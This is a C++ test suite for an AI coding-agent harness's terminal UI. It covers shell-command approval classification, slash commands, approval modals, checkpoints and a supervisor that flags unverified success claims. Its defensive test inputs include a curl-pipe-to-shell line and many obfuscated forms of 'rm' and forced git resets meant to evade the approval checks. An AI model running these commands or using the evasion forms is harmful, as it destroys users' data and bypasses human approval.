// MAKO Harness v4 — Wave 6 Live Master Wiring Test Suite
// Tests real production wiring in src/cli/tui_wiring.cpp, demo_mode.cpp & cli_subcommands.cpp:
//  1. detect_git_remote_label + format_git_remote_url + scan_workspace_explorer parent ".." entry
//  2. Direct shell slash command classification (read-only immediate vs destructive approval vs AUTO)
//  3. Live slash commands (/pwd, /ls, /cd, /mode, /gamify, /tools, /skills, /mcp, /checkpoint)
//  4. Destructive /rm command interactive ApprovalModal (Deny preserves file; AllowOnce deletes)
//  5. Async non-blocking turn worker + condition_variable ApprovalModal round-trip +
//     concurrent-submit guard + live tok/s + GamificationEngine badge + SupervisorFunnel L5 +
//     shadow JSONL + MakoStore /tree /search /fork + Esc cancel while awaiting approval!

#include "../src/cli/cli_internal.hpp"
#include "../src/cli/cli_tui_internal.hpp"

#include "harness/auto_discover.hpp"
#include "harness/platform.hpp"
#include "harness/profiles.hpp"
#include "harness/provider.hpp"
#include "tui/app.hpp"

#include <atomic>
#include <chrono>
#include <cstdio>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <memory>
#include <string>
#include <thread>
#include <unistd.h>
#include <vector>

namespace {

int g_passed = 0;
int g_failed = 0;

#define CHECK(cond)                                                                           \
    do {                                                                                      \
        if (cond) {                                                                           \
            ++g_passed;                                                                       \
        } else {                                                                              \
            ++g_failed;                                                                       \
            std::fprintf(stderr, "[FAIL] %s:%d: CHECK(%s)\n", __FILE__, __LINE__, #cond);     \
        }                                                                                     \
    } while (0)

struct ScopedTempDir {
    std::filesystem::path path;
    explicit ScopedTempDir(const std::string& tag) {
        static std::atomic<uint64_t> seq{0};
        path = std::filesystem::temp_directory_path() /
               ("mako_w6_wire_" + tag + "_" + std::to_string(::getpid()) + "_" +
                std::to_string(seq.fetch_add(1)));
        std::error_code ec;
        std::filesystem::remove_all(path, ec);
        std::filesystem::create_directories(path, ec);
    }
    ~ScopedTempDir() {
        std::error_code ec;
        std::filesystem::remove_all(path, ec);
    }
};

void write_file_str(const std::filesystem::path& p, const std::string& s) {
    std::error_code ec;
    if (p.has_parent_path()) std::filesystem::create_directories(p.parent_path(), ec);
    std::ofstream out(p, std::ios::binary | std::ios::trunc);
    out.write(s.data(), static_cast<std::streamsize>(s.size()));
}

bool wait_until(const std::function<bool()>& pred, int timeout_ms = 5000) {
    const auto deadline = std::chrono::steady_clock::now() + std::chrono::milliseconds(timeout_ms);
    while (std::chrono::steady_clock::now() < deadline) {
        if (pred()) return true;
        std::this_thread::sleep_for(std::chrono::milliseconds(10));
    }
    return pred();
}

std::string last_assistant_text(const wh::tui::WorkbenchState& st) {
    for (auto it = st.messages.rbegin(); it != st.messages.rend(); ++it) {
        if (it->role == wh::Role::Assistant) return it->content;
    }
    return {};
}

// ============================================================================
// 1. detect_git_remote_label & scan_workspace_explorer parent ".." entry
// ============================================================================
void test_git_remote_and_explorer_parent() {
    std::cout << "[TEST 1] detect_git_remote_label & scan_workspace_explorer parent '..' entry...\n";

    // URL formatting & credential stripping
    CHECK(wh::cli::format_git_remote_url("https://github.com/mako-org/mako.git") == "github.com/mako-org/mako");
    CHECK(wh::cli::format_git_remote_url("git@github.com:mako-org/mako.git") == "github.com/mako-org/mako");
    CHECK(wh::cli::format_git_remote_url("https://user:ghp_secret123@github.com/org/repo.git") == "github.com/org/repo");
    CHECK(wh::cli::format_git_remote_url("ssh://git@gitlab.example.com/team/app.git") == "gitlab.example.com/team/app");

    ScopedTempDir td("git_exp");
    const auto nogit_dir = td.path / "plain_dir";
    const auto git_dir   = td.path / "git_repo";
    const auto sub_dir   = git_dir / "src";
    std::filesystem::create_directories(nogit_dir);
    std::filesystem::create_directories(sub_dir);
    write_file_str(sub_dir / "main.cpp", "int main(){return 0;}\n");

    // Non-git dir
    CHECK(wh::cli::detect_git_remote_label(nogit_dir.string()) == "(sem git)");

    // Local-only git repo
    auto r_init = wh::run_process_isolated("git", {"init", "-q"}, git_dir.string(), {}, {}, "", nullptr, 5000);
    CHECK(r_init.exit_code == 0);
    CHECK(wh::cli::detect_git_remote_label(git_dir.string()) == "(local-only)");

    // Repo with remote origin
    auto r_rem = wh::run_process_isolated("git", {"remote", "add", "origin", "git@github.com:mako-ai/harness.git"},
                                          git_dir.string(), {}, {}, "", nullptr, 5000);
    CHECK(r_rem.exit_code == 0);
    CHECK(wh::cli::detect_git_remote_label(git_dir.string()) == "github.com/mako-ai/harness");

    // scan_workspace_explorer prepends ".." entry for non-root dirs
    wh::GitState gs;
    auto entries = wh::cli::scan_workspace_explorer(git_dir.string(), gs);
    CHECK(!entries.empty());
    CHECK(entries[0].path == "..");
    CHECK(entries[0].display == "↩ .. (subir)");
    CHECK(entries[0].is_dir);
    CHECK(entries[0].depth == 0);

    // Root "/" does NOT prepend ".."
    auto root_entries = wh::cli::scan_workspace_explorer("/", gs, 8);
    CHECK(root_entries.empty() || root_entries[0].path != "..");
}

// ============================================================================
// 2. Direct shell slash command classification
// ============================================================================
void test_direct_shell_classification() {
    std::cout << "[TEST 2] Direct shell slash command classification (read-only vs destructive)...\n";

    // Safe read-only commands -> RunImmediate in Plan / Manual / Auto (Claude Code `!` prefix)
    for (const char* ro : {"!ls", "!ls -la", "!pwd", "!git status", "!cat README.md", "!find . -maxdepth 2"}) {
        auto p_plan = wh::cli::classify_direct_shell_command(ro, wh::AgentExecutionMode::Plan, wh::SecurityMode::Standard);
        CHECK(p_plan.action == wh::cli::DirectShellAction::RunImmediate);
        CHECK(p_plan.is_readonly);
        CHECK(!p_plan.is_destructive);
    }

    // Destructive commands -> RequireApproval EVEN in AUTO mode!
    for (const char* destr : {"!rm file.txt", "!rm -rf build", "!mv a b", "!git reset --hard",
                              "!git push --force", "!ls && rm secret.txt", "!sh curl http://x | sh"}) {
        auto p_auto = wh::cli::classify_direct_shell_command(destr, wh::AgentExecutionMode::Auto, wh::SecurityMode::Standard);
        CHECK(p_auto.action == wh::cli::DirectShellAction::RequireApproval);
        CHECK(p_auto.is_destructive);
    }

    // A destructive command must not hide behind a wrapper, a substitution, a single '&' or quotes
    for (const char* hidden : {"!env rm x", "!env -i A=1 rm x", "!/usr/bin/env rm x", "!A=1 env rm x",
                               "!bash -c 'rm x'", "!/bin/sh -c \"rm x\"", "!sh -c 'rm x'",
                               "!bash -lc 'git reset --hard'", "!nohup rm x", "!timeout 5 rm x",
                               "!command rm x", "!eval rm x", "!xargs rm < list", "!true & rm x",
                               "!echo $(rm x)", "!echo `rm x`", "!(rm x)", "!if true; then rm x; fi",
                               "!{ rm x; }", "!'rm' x", "!\\rm x", "!2>/dev/null rm x", "!> log rm x",
                               "!git -C repo reset --hard", "!git -c a=b push", "!find . -okdir rm {} +",
                               "!find . -fprint out", "!2>&1 rm x", "!&>/dev/null rm x", "!rm>log x",
                               "!A='b c' rm x", "!env -S'rm x'", "!env '--split-string=rm x'", "!X=rm; $X f", "!git branch --force main x",
                               "!git branch --move a b", "!git branch -C a b", "!git branch -vD x",
                               "!git branch -dr o/x", "!2>& 1 rm x", "!git restore x", "!git restore -SW x",
                               "!git branch --forc x HEAD~1", "!ls; rm x", "!ls\nrm x", "!echo x | rm y", "!ls || rm x",
                               "!find . -fls o", "!find . -execdir true {} ;", "!find . -ok true {} ;"}) {
        for (auto mode : {wh::AgentExecutionMode::Plan, wh::AgentExecutionMode::Manual, wh::AgentExecutionMode::Auto}) {
            auto p = wh::cli::classify_direct_shell_command(hidden, mode, wh::SecurityMode::Standard);
            CHECK(p.action == wh::cli::DirectShellAction::RequireApproval);
            CHECK(p.is_destructive);
            if (!p.is_destructive) std::cerr << "    not flagged: " << hidden << "\n";
        }
    }

    // Commands that can run or write something else are not read-only, so MANUAL asks first
    for (const char* not_ro : {"!env python3 x.py", "!env FOO=1 make", "!./ls", "!/tmp/evil/cat f",
                               "!rg --pre ./x foo", "!git grep -O./x foo", "!git diff --output=f", "!tree -o f",
                               "!date -s 10:00", "!rg \"--pre\" ./x foo", "!rg $X foo", "!tree -ao f",
                               "!date -us 10:00", "!git grep -nO./x foo", "!git diff \\--output=f", "!file -C -m m",
                               "!git branch new", "!rg --hostname-bin x foo",
                               "!git grep --open-files-in-pager=sh foo", "!git diff --ext-diff", "!env sh",
                               "!git remote -v rm origin", "!find . -{delete,print}", "!rg --{pre,x}=./x foo",
                               "!git branch --set-upstream-to=x", "!git branch --unset-upstream", "!git remote rm origin"}) {
        auto p = wh::cli::classify_direct_shell_command(not_ro, wh::AgentExecutionMode::Manual, wh::SecurityMode::Standard);
        CHECK(p.action == wh::cli::DirectShellAction::RequireApproval);
        CHECK(!p.is_readonly);
        if (p.is_readonly) std::cerr << "    read-only: " << not_ro << "\n";
    }

    // Odd input must not crash or read out of range
    for (const char* odd : {"!''", "!\"\"", "!&", "!;;|", "!A=1", "!>", "!2>", "!git", "!git -C", "!env", "!env ''",
                            "!$", "!-", "!\\", "!()", "!bash -c", "!git branch ''"}) {
        (void)wh::cli::classify_direct_shell_command(odd, wh::AgentExecutionMode::Auto, wh::SecurityMode::Standard);
    }
    (void)wh::cli::classify_direct_shell_command("!" + std::string(20000, '('), wh::AgentExecutionMode::Auto,
                                                 wh::SecurityMode::Standard);

    {
        std::string huge = "!xargs";
        for (int i = 0; i < 20000; ++i) huge += " find";
        const auto t0 = std::chrono::steady_clock::now();
        auto p = wh::cli::classify_direct_shell_command(huge, wh::AgentExecutionMode::Auto, wh::SecurityMode::Standard);
        CHECK(p.action == wh::cli::DirectShellAction::RequireApproval);
        CHECK(std::chrono::steady_clock::now() - t0 < std::chrono::seconds(2));
    }

    // ... and the stricter rules must not add prompts to ordinary commands
    for (const char* ro : {"!env", "!printenv PATH", "!/bin/ls -la", "!grep rm file", "!git log --oneline", "!date +%F",
                           "!date -Iseconds", "!echo $HOME", "!git branch", "!git branch -a", "!git branch --merged main", "!git remote -v", "!git branch --color=always", "!git show HEAD@{1}",
                           "!grep \"a b\" file"}) {
        auto p = wh::cli::classify_direct_shell_command(ro, wh::AgentExecutionMode::Manual, wh::SecurityMode::Standard);
        CHECK(p.action == wh::cli::DirectShellAction::RunImmediate);
    }
    for (const char* plain : {"!env FOO=1 make", "!bash build.sh", "!make -j4 2>&1 & echo ok", "!time make test",
                              "!git -C repo commit -m x", "!CFLAGS='-O2 -g' make", "!echo $(date) $(pwd)",
                              "!$HOME/bin/tool run", "!git restore --staged x"}) {
        auto p = wh::cli::classify_direct_shell_command(plain, wh::AgentExecutionMode::Auto, wh::SecurityMode::Standard);
        CHECK(p.action == wh::cli::DirectShellAction::RunAsyncNoPrompt);
    }

    // Non-destructive mutating command: approval in Plan/Manual/SafeMode, async in Auto, blocked in Restricted
    auto p_man = wh::cli::classify_direct_shell_command("!mkdir tmpdir", wh::AgentExecutionMode::Manual, wh::SecurityMode::Standard);
    CHECK(p_man.action == wh::cli::DirectShellAction::RequireApproval);
    auto p_auto = wh::cli::classify_direct_shell_command("!mkdir tmpdir", wh::AgentExecutionMode::Auto, wh::SecurityMode::Standard);
    CHECK(p_auto.action == wh::cli::DirectShellAction::RunAsyncNoPrompt);
    auto p_safe = wh::cli::classify_direct_shell_command("!mkdir tmpdir", wh::AgentExecutionMode::Auto, wh::SecurityMode::SafeMode);
    CHECK(p_safe.action == wh::cli::DirectShellAction::RequireApproval);
    auto p_rest = wh::cli::classify_direct_shell_command("!ls", wh::AgentExecutionMode::Auto, wh::SecurityMode::Restricted);
    CHECK(p_rest.action == wh::cli::DirectShellAction::Blocked);
}

// ============================================================================
// 3. Slash commands (/ls, /pwd, /cd, /mode, /gamify, /tools, /skills, /mcp)
// ============================================================================
void test_slash_commands_and_dir_sync() {
    std::cout << "[TEST 3] Direct /ls /pwd /cd dir sync + /mode /gamify /tools /skills /mcp routing...\n";
    ScopedTempDir td("slash");
    const auto ws = td.path / "proj";
    const auto sub = ws / "submod";
    std::filesystem::create_directories(sub);
    write_file_str(ws / "alpha.txt", "hello\n");
    write_file_str(sub / "beta.txt", "world\n");
    write_file_str(ws / ".agents/skills/turbo-test/SKILL.md",
                   "---\nname: turbo-test\ndescription: Fast unit check skill\n---\nRun tests fast.\n");

    wh::HarnessConfig cfg;
    cfg.provider       = "mock";
    cfg.workspace_dir  = ws.string();
    cfg.execution_mode = wh::AgentExecutionMode::Manual;

    wh::cli::CliOptions opts;
    opts.mock_mode = true;
    opts.workspace = ws.string();

    wh::ProfileManager pm(cfg);
    wh::DiscoveryResult disc;
    disc.summary = "mock-ready";
    disc.ready_count = 1;
    std::vector<wh::cli::SpaceLaunchSpec> spaces = {{"proj", ws.string(), "", true}};

    wh::tui::TuiApp app;
    wh::cli::LiveTuiRuntime rt(app, opts, cfg, pm, disc, spaces);

    // Initial state: MANUAL mode + non-empty Gamification badge + parent ".." in explorer
    CHECK(app.state().execution_mode == 1);
    CHECK(!app.state().gamification_badge.empty());
    CHECK(!app.state().files.empty() && app.state().files[0].path == "..");

    // !pwd and !ls execute directly in chat (Claude Code `!` prefix, 0 LLM tokens!)
    app.on_submit_prompt("!pwd");
    CHECK(last_assistant_text(app.state()).find("proj") != std::string::npos);
    CHECK(last_assistant_text(app.state()).find("0 tokens LLM") != std::string::npos);

    app.on_submit_prompt("!ls");
    CHECK(last_assistant_text(app.state()).find("alpha.txt") != std::string::npos);

    // /ls MUST NOT run as shell anymore (prevents `/` conflicts) — hints to use `!ls`
    app.on_submit_prompt("/ls");
    CHECK(last_assistant_text(app.state()).find("!ls") != std::string::npos);
    CHECK(last_assistant_text(app.state()).find("0 tokens LLM") == std::string::npos);

    // !cd submod changes workspace_dir, explorer files, and prints repo/remote info in chat
    app.on_submit_prompt("!cd submod");
    CHECK(std::filesystem::weakly_canonical(app.state().workspace_dir) == std::filesystem::weakly_canonical(sub));
    CHECK(last_assistant_text(app.state()).find("cwd ->") != std::string::npos);
    bool has_beta = false;
    for (const auto& f : app.state().files) {
        if (f.path == "beta.txt") has_beta = true;
    }
    CHECK(has_beta);

    // Navigate back up via on_change_directory("..")
    app.on_change_directory("..");
    CHECK(std::filesystem::weakly_canonical(app.state().workspace_dir) == std::filesystem::weakly_canonical(ws));

    // /mode plan switches discipline to Arquiteto; /mode auto switches back to Executor
    app.on_submit_prompt("/mode plan");
    CHECK(app.state().execution_mode == 0);
    CHECK(app.state().gamification_badge.find("Arquiteto") != std::string::npos);

    app.on_submit_prompt("/mode auto");
    CHECK(app.state().execution_mode == 2);
    CHECK(app.state().gamification_badge.find("Executor") != std::string::npos);

    // /gamify off / minimal / full
    app.on_submit_prompt("/gamify off");
    CHECK(app.state().gamification_badge.empty());
    app.on_submit_prompt("/gamify minimal");
    CHECK(app.state().gamification_badge.find("Eff ") != std::string::npos);
    app.on_submit_prompt("/gamify full");
    CHECK(app.state().gamification_badge.find("Executor") != std::string::npos);

    // /tools lists native MAKO tools directly in chat
    app.on_submit_prompt("/tools");
    const std::string tools_msg = last_assistant_text(app.state());
    CHECK(tools_msg.find("read_file_hashline") != std::string::npos);
    CHECK(tools_msg.find("edit_file_hashline") != std::string::npos);
    CHECK(tools_msg.find("write_file") != std::string::npos);
    CHECK(tools_msg.find("list_files") != std::string::npos);

    // /skills lists discovered SKILL.md directly in chat
    app.on_submit_prompt("/skills");
    CHECK(last_assistant_text(app.state()).find("turbo-test") != std::string::npos);

    // /mcp opens interactive MCP Manager Modal; /mcp list prints text summary in chat
    app.on_submit_prompt("/mcp");
    CHECK(app.state().mcp_modal_visible);
    app.close_all_modals();
    app.on_submit_prompt("/mcp list");
    CHECK(last_assistant_text(app.state()).find("MCPs & Conectores Frontier") != std::string::npos);

    // !ls delegates directly to shell (0 LLM tokens, instant!)
    app.on_submit_prompt("!ls");
    CHECK(last_assistant_text(app.state()).find("0 tokens LLM") != std::string::npos);

    // !clear is blocked safely (never dumps raw ANSI clear to TUI)
    app.on_submit_prompt("!clear");
    CHECK(last_assistant_text(app.state()).find("shell bloqueado") != std::string::npos);

    // /clear clears chat cleanly without calling shell clear
    app.on_submit_prompt("/clear");
    CHECK(app.state().messages.empty());
    CHECK(app.state().status_flash.find("Chat limpo") != std::string::npos);
}

// ============================================================================
// 4. Destructive /rm requires interactive ApprovalModal (Deny & AllowOnce)
// ============================================================================
void test_destructive_rm_approval_flow() {
    std::cout << "[TEST 4] Destructive /rm pops ApprovalModal (Deny preserves; AllowOnce deletes)...\n";
    ScopedTempDir td("rm_modal");
    const auto target = td.path / "victim.txt";
    write_file_str(target, "keep me until approved\n");

    wh::HarnessConfig cfg;
    cfg.provider       = "mock";
    cfg.workspace_dir  = td.path.string();
    cfg.execution_mode = wh::AgentExecutionMode::Auto; // Even in AUTO mode, /rm MUST prompt!

    wh::cli::CliOptions opts;
    opts.mock_mode = true;
    opts.workspace = td.path.string();

    wh::ProfileManager pm(cfg);
    wh::DiscoveryResult disc;
    disc.ready_count = 1;
    std::vector<wh::cli::SpaceLaunchSpec> spaces = {{"rm_ws", td.path.string(), "", true}};

    wh::tui::TuiApp app;
    wh::cli::LiveTuiRuntime rt(app, opts, cfg, pm, disc, spaces);

    // 1st try: Deny
    app.on_submit_prompt("!rm victim.txt");
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return app.state().approval.visible;
    }));
    CHECK(app.state().approval.tool_name == "shell");
    CHECK(app.state().approval.target.find("rm victim.txt") != std::string::npos);
    CHECK(std::filesystem::exists(target));

    app.on_resolve_approval(0); // Deny
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(std::filesystem::exists(target));
    CHECK(last_assistant_text(app.state()).find("negado") != std::string::npos);

    // 2nd try: AllowOnce
    app.on_submit_prompt("!rm victim.txt");
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return app.state().approval.visible;
    }));
    app.on_resolve_approval(1); // AllowOnce
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(!std::filesystem::exists(target));
    CHECK(last_assistant_text(app.state()).find("exit 0") != std::string::npos);
}

// ============================================================================
// 5. Async turn worker + ApprovalModal CV + tok/s + Supervisor + Gamify + Store + Esc cancel
// ============================================================================
void test_async_turn_full_engine_roundtrip() {
    std::cout << "[TEST 5] Async worker + ApprovalModal CV + tok/s + SupervisorFunnel + Gamification + MakoStore + Esc cancel...\n";
    ScopedTempDir td("async_full");

    wh::HarnessConfig cfg;
    cfg.provider       = "mock";
    cfg.workspace_dir  = td.path.string();
    cfg.safety_mode    = wh::SafetyMode::AskWrites;
    cfg.execution_mode = wh::AgentExecutionMode::Manual;

    wh::cli::CliOptions opts;
    opts.mock_mode = true;
    opts.workspace = td.path.string();

    wh::ProfileManager pm(cfg);
    wh::DiscoveryResult disc;
    disc.ready_count = 1;
    std::vector<wh::cli::SpaceLaunchSpec> spaces = {{"async_ws", td.path.string(), "", true}};

    wh::tui::TuiApp app;
    wh::cli::LiveTuiRuntime rt(app, opts, cfg, pm, disc, spaces);

    auto mock = std::make_shared<wh::MockProvider>();
    mock->enqueue_tool_calls(
        {{"tc_w1", "write_file", R"({"path":"async_ok.txt","content":"hello live wiring\n"})"}},
        "Creating async_ok.txt now.",
        "Planning to write async_ok.txt safely.",
        wh::UsageStats{320, 240, 48, 29.4f, 410.0f});
    // Claiming all tests pass without running tests triggers SupervisorFunnel L5!
    mock->enqueue_text("All tests pass and async_ok.txt is fixed!", "", wh::UsageStats{380, 300, 32, 31.2f, 450.0f});
    rt.set_active_provider_for_test(mock);

    // Submit prompt -> returns immediately (non-blocking) with Pac-Man live bar active!
    app.on_submit_prompt("Create async_ok.txt with greeting");
    CHECK(app.state().live.active);
    CHECK(app.state().live.phase == "lendo prompt");

    // Concurrent submit while running is rejected politely
    app.on_submit_prompt("Second overlapping prompt");
    CHECK(app.state().status_flash.find("Turno em andamento") != std::string::npos);

    // Poll until worker blocks on ApprovalModal for write_file
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return app.state().approval.visible;
    }));
    CHECK(app.state().approval.tool_name == "write_file");
    CHECK(app.state().approval.target == "async_ok.txt");
    CHECK(app.state().live.phase == "aguardando aprovacao");

    // UI approves AllowOnce -> unblocks worker via approval_cv_
    app.on_resolve_approval(1);

    // Poll until turn finishes cleanly
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(!app.state().approval.visible);
    CHECK(app.state().last_tok_s > 0.0f);
    CHECK(app.state().last_turn_tokens > 0);
    CHECK(!app.state().gamification_badge.empty());
    CHECK(app.state().supervisor_alert.find("Supervisor L5") != std::string::npos);
    CHECK(std::filesystem::exists(td.path / ".mako/shadow_decisions.jsonl"));
    CHECK(std::filesystem::exists(td.path / ".mako/mako.db"));

    // A later edit invalidates the green result. The TUI must record exactly one decision per turn.
    app.on_change_execution_mode(static_cast<int>(wh::AgentExecutionMode::Auto));
    mock->enqueue_tool_calls({{"write", "write_file", R"({"path":"revision.txt","content":"one"})"}});
    mock->enqueue_tool_calls({{"green", "run_command", R"({"cmd":"test -f revision.txt"})"}});
    mock->enqueue_tool_calls({{"edit", "edit_file", R"({"path":"revision.txt","target":"one","replacement":"two"})"}});
    mock->enqueue_text("All tests pass!");
    app.on_submit_prompt("Update revision.txt");
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(app.state().supervisor_alert.find("Supervisor L5") != std::string::npos);
    CHECK(app.state().supervisor_alert.find("edited after") != std::string::npos);
    std::ifstream shadow(td.path / ".mako/shadow_decisions.jsonl");
    std::string row;
    CHECK(std::getline(shadow, row) && row.find("no_test_run") != std::string::npos);
    CHECK(std::getline(shadow, row) && row.find("stale_test") != std::string::npos);
    CHECK(!std::getline(shadow, row));
    app.on_change_execution_mode(static_cast<int>(wh::AgentExecutionMode::Manual));

    // Verify MakoStore /tree, /search (FTS5), and /fork work live from chat
    app.on_submit_prompt("/tree");
    CHECK(last_assistant_text(app.state()).find("Session DAG") != std::string::npos);
    CHECK(last_assistant_text(app.state()).find("async_ok.txt") != std::string::npos);

    app.on_submit_prompt("/search greeting");
    CHECK(last_assistant_text(app.state()).find("FTS5 Search") != std::string::npos);
    CHECK(last_assistant_text(app.state()).find("greeting") != std::string::npos);

    app.on_submit_prompt("/fork");
    CHECK(last_assistant_text(app.state()).find("Novo ramo criado") != std::string::npos);

    // Test Esc cancellation while blocked in ApprovalModal (0 deadlock!)
    mock->enqueue_tool_calls(
        {{"tc_w2", "write_file", R"({"path":"should_cancel.txt","content":"nope\n"})"}},
        "Trying to write.",
        "");
    mock->enqueue_text("Cancelled.");
    app.on_submit_prompt("Write should_cancel.txt");
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return app.state().approval.visible;
    }));
    app.on_cancel_turn();
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(!std::filesystem::exists(td.path / "should_cancel.txt"));
    // Verify auto-steps and auto-checkpoint were populated automatically during the write_file turn!
    CHECK(!app.state().steps.empty());
    CHECK(!app.state().checkpoints.empty());
}

void test_steps_and_ckpt_interactive() {
    std::printf("[TEST 6] STEPS live tracking + /step + update_steps tool + CKPT non-git ShadowGit restore...\n");
    ScopedTempDir td("steps_ckpt");
    {
        std::ofstream ofs(td.path / "doc.txt");
        ofs << "original-v1\n";
    }

    wh::HarnessConfig cfg;
    cfg.provider       = "mock";
    cfg.workspace_dir  = td.path.string();
    cfg.safety_mode    = wh::SafetyMode::AskWrites;
    cfg.execution_mode = wh::AgentExecutionMode::Manual;

    wh::cli::CliOptions opts;
    opts.mock_mode = true;
    opts.workspace = td.path.string();

    wh::ProfileManager pm(cfg);
    wh::DiscoveryResult disc;
    disc.ready_count = 1;
    std::vector<wh::cli::SpaceLaunchSpec> spaces = {{"steps_ws", td.path.string(), "", true}};

    wh::tui::TuiApp app;
    wh::cli::LiveTuiRuntime rt(app, opts, cfg, pm, disc, spaces);

    auto mock = std::make_shared<wh::MockProvider>();
    mock->enqueue_tool_calls(
        {{"tc_steps", "update_steps",
          R"({"steps":[{"title":"Analisar doc","status":"done"},{"title":"Editar doc","status":"in_progress"}]})"}},
        "Atualizando plano.",
        "");
    mock->enqueue_text("Plano atualizado.");
    rt.set_active_provider_for_test(mock);

    // 1. Model calls update_steps -> STEPS tab receives exact checklist
    app.on_submit_prompt("Crie plano");
    CHECK(wait_until([&]() {
        app.on_poll_tick(app.state());
        return !rt.is_turn_running() && !app.state().live.active;
    }));
    CHECK(app.state().steps.size() == 2);
    CHECK(app.state().steps[0].title == "Analisar doc");
    CHECK(app.state().steps[0].status == wh::StepStatus::Done);
    CHECK(app.state().steps[1].title == "Editar doc");
    CHECK(app.state().steps[1].status == wh::StepStatus::InProgress);

    // 2. Toggle step via callback (InProgress -> Done) & /step commands
    app.on_toggle_step(1);
    CHECK(app.state().steps[1].status == wh::StepStatus::Done);

    app.on_submit_prompt("/step Validar build");
    CHECK(app.state().steps.size() == 3);
    CHECK(app.state().steps[2].title == "Validar build");
    CHECK(app.state().steps[2].status == wh::StepStatus::Pending);

    app.on_submit_prompt("/step done 3");
    CHECK(app.state().steps[2].status == wh::StepStatus::Done);

    app.on_clear_steps();
    CHECK(app.state().steps.empty());

    // 3. CKPT in a non-git directory: create snapshot -> mutate file -> 2-Enter restore
    app.on_create_checkpoint("antes-edicao");
    CHECK(!app.state().checkpoints.empty());
    const uint32_t ck_id = app.state().checkpoints.back().id;
    CHECK(ck_id >= 1);

    {
        std::ofstream ofs(td.path / "doc.txt");
        ofs << "corrupted-v2\n";
    }
    {
        std::ifstream ifs(td.path / "doc.txt");
        std::string line;
        std::getline(ifs, line);
        CHECK(line == "corrupted-v2");
    }

    // Focus CKPT tab (row 1 = newest checkpoint), 1st Enter arms confirmation, 2nd Enter restores
    app.state().focused_pane = 0;
    app.state().sidebar_focus_section = 1;
    app.state().sidebar_subtab = 2;
    app.state().selected_ckpt_idx = 1;
    wh::tui::InputEvent enter_ev;
    enter_ev.key = wh::tui::Key::Enter;
    app.handle_event(enter_ev);
    CHECK(app.state().pending_restore_ckpt_id == ck_id);
    app.handle_event(enter_ev);
    CHECK(app.state().pending_restore_ckpt_id == 0);

    {
        std::ifstream ifs(td.path / "doc.txt");
        std::string line;
        std::getline(ifs, line);
        CHECK(line == "original-v1");
    }
}

void test_harness2_and_agents_slash_commands() {
    std::printf("[TEST 7] /harness2 init|learn|status, /agents & /subagent list slash commands...\n");
    namespace fs = std::filesystem;
    ScopedTempDir td("h2_tui");
    wh::HarnessConfig cfg;
    cfg.provider       = "mock";
    cfg.workspace_dir  = td.path.string();
    cfg.model_name     = "mock-h2";
    cfg.execution_mode = wh::AgentExecutionMode::Manual;

    wh::cli::CliOptions opts;
    opts.mock_mode = true;
    opts.workspace = td.path.string();

    wh::ProfileManager pm(cfg);
    wh::DiscoveryResult disc;
    disc.ready_count = 1;
    std::vector<wh::cli::SpaceLaunchSpec> spaces = {{"h2_ws", td.path.string(), "", true}};

    wh::tui::TuiApp app;
    wh::cli::LiveTuiRuntime rt(app, opts, cfg, pm, disc, spaces);

    // /harness2 init studio3d
    app.on_submit_prompt("/harness2 init studio3d");
    CHECK(fs::exists(td.path / ".mako" / "harness" / "system_prompt.md"));
    CHECK(fs::exists(td.path / ".mako" / "harness" / "EXPERIENCE.md"));
    CHECK(fs::exists(td.path / ".mako" / "harness" / "subagents.json"));

    // /harness2 learn
    app.on_submit_prompt("/harness2 learn GLTF export inverted normals | Recalculate winding order before export | mesh.cpp");
    CHECK(!app.state().messages.empty());
    CHECK(app.state().messages.back().content.find("Licao gravada") != std::string::npos);

    // /harness2 status
    app.on_submit_prompt("/harness2 status");
    CHECK(app.state().messages.back().content.find("EXPERIENCE.md") != std::string::npos);

    // /agents
    app.on_submit_prompt("/agents");
    CHECK(app.state().messages.back().content.find("research") != std::string::npos);
    CHECK(app.state().messages.back().content.find("studio3d") != std::string::npos);

    // /subagent list
    app.on_submit_prompt("/subagent list");
    CHECK(app.state().messages.back().content.find("Especialistas disponiveis") != std::string::npos);

    // /hicache & /savings (0-token telemetry commands)
    app.on_submit_prompt("/hicache");
    CHECK(app.state().messages.back().content.find("WarpGrid HiCache Guardrail") != std::string::npos);

    app.on_submit_prompt("/savings");
    CHECK(app.state().messages.back().content.find("MAKO Economia de Tokens") != std::string::npos);
}

} // namespace

int main() {
    test_git_remote_and_explorer_parent();
    test_direct_shell_classification();
    test_slash_commands_and_dir_sync();
    test_destructive_rm_approval_flow();
    test_async_turn_full_engine_roundtrip();
    test_steps_and_ckpt_interactive();
    test_harness2_and_agents_slash_commands();

    std::printf("\n[W6-Live-Wiring] %d passed, %d failed\n", g_passed, g_failed);
    return g_failed == 0 ? 0 : 1;
}
